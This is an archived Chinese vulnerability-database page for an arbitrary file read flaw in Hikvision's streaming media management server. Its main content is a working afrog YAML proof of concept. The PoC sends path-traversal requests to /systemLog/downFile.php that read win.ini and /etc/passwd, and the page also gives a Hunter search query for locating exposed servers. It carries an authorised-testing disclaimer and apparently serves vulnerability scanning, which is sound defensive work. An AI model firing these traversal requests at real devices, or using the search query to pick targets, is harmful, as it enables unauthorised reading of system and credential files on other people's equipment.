---
title: 'hikvision-downfle-fileread: 海康威视流媒体管理服务器后台任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: 海康威视
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-downfle-fileread.yaml
biupoc_url: https://poc.biu.life/ti/cmdvbPCzthPhCyGzCeoOY1A6h6ecUBQjP0BtbXwSlGKezqRr3wI50ujcDgVHNwLqGwaGsnkkObVZmrt26s5UJQUSvpazDtCQfMz2tlZUdRKDrAGpnb9TSL_SWaoPmaBlM_EQmKSguCNjyYaqCZykBxlJsrvzek9yqQ
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/HIKVISION%20%E6%B5%81%E5%AA%92%E4%BD%93%E7%AE%A1%E7%90%86%E6%9C%8D%E5%8A%A1%E5%99%A8%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%20CNVD-2021-14544.md
- https://www.cnblogs.com/zcg-cpdd/p/14595644.html
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20%E6%B5%81%E5%AA%92%E4%BD%93%E7%AE%A1%E7%90%86%E6%9C%8D%E5%8A%A1%E5%99%A8%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%20CNVD-2021-14544.html
- https://github.com/tzwlhack/Vulnerability/blob/main/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%20%E6%B5%81%E5%AA%92%E4%BD%93%E7%AE%A1%E7%90%86%E6%9C%8D%E5%8A%A1%E5%99%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96-%E9%80%9A%E7%94%A8%E5%BC%B1%E5%8F%A3%E4%BB%A4%20CNVD-2021-14544.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-16007
- https://cn-sec.com/archives/2198075.html
- https://blog.csdn.net/qq_45742511/article/details/115318986
- https://avd.aliyun.com/detail?id=AVD-2021-896536
---

# hikvision-downfle-fileread: 海康威视流媒体管理服务器后台任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cmdvbPCzthPhCyGzCeoOY1A6h6ecUBQjP0BtbXwSlGKezqRr3wI50ujcDgVHNwLqGwaGsnkkObVZmrt26s5UJQUSvpazDtCQfMz2tlZUdRKDrAGpnb9TSL_SWaoPmaBlM_EQmKSguCNjyYaqCZykBxlJsrvzek9yqQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：海康威视
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

hunter: web.title="流媒体管理服务器"

## PoC

```yaml
id: hikvision-downfle-fileread

info:
  name: 海康威视流媒体管理服务器后台任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    hunter: web.title="流媒体管理服务器"
  reference:
    - https://mp.weixin.qq.com/s/khra2Z6U57kktxGooUEu-A
  tags: hikvision,fileread
  created: 2024/01/06

rules:
  r0:
    request:
      method: GET
      path: /systemLog/downFile.php?fileName=../../../../../../../../../../../../../../../windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support')
  r1:
    request:
      method: GET
      path: /systemLog/downFile.php?fileName=../../../../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_hikvision-downfle-fileread-海康威视流媒体管理服务器后台任意文件读取漏洞.yaml`](../../pocs/2025/2025_hikvision-downfle-fileread-海康威视流媒体管理服务器后台任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hikvision-downfle-fileread.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/HIKVISION%20%E6%B5%81%E5%AA%92%E4%BD%93%E7%AE%A1%E7%90%86%E6%9C%8D%E5%8A%A1%E5%99%A8%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%20CNVD-2021-14544.md
- https://www.cnblogs.com/zcg-cpdd/p/14595644.html
- https://peiqi.wgpsec.org/wiki/iot/HIKVISION/HIKVISION%20%E6%B5%81%E5%AA%92%E4%BD%93%E7%AE%A1%E7%90%86%E6%9C%8D%E5%8A%A1%E5%99%A8%20%E5%90%8E%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%20CNVD-2021-14544.html
- https://github.com/tzwlhack/Vulnerability/blob/main/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%20%E6%B5%81%E5%AA%92%E4%BD%93%E7%AE%A1%E7%90%86%E6%9C%8D%E5%8A%A1%E5%99%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96-%E9%80%9A%E7%94%A8%E5%BC%B1%E5%8F%A3%E4%BB%A4%20CNVD-2021-14544.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-16007
- https://cn-sec.com/archives/2198075.html
- https://blog.csdn.net/qq_45742511/article/details/115318986
- https://avd.aliyun.com/detail?id=AVD-2021-896536
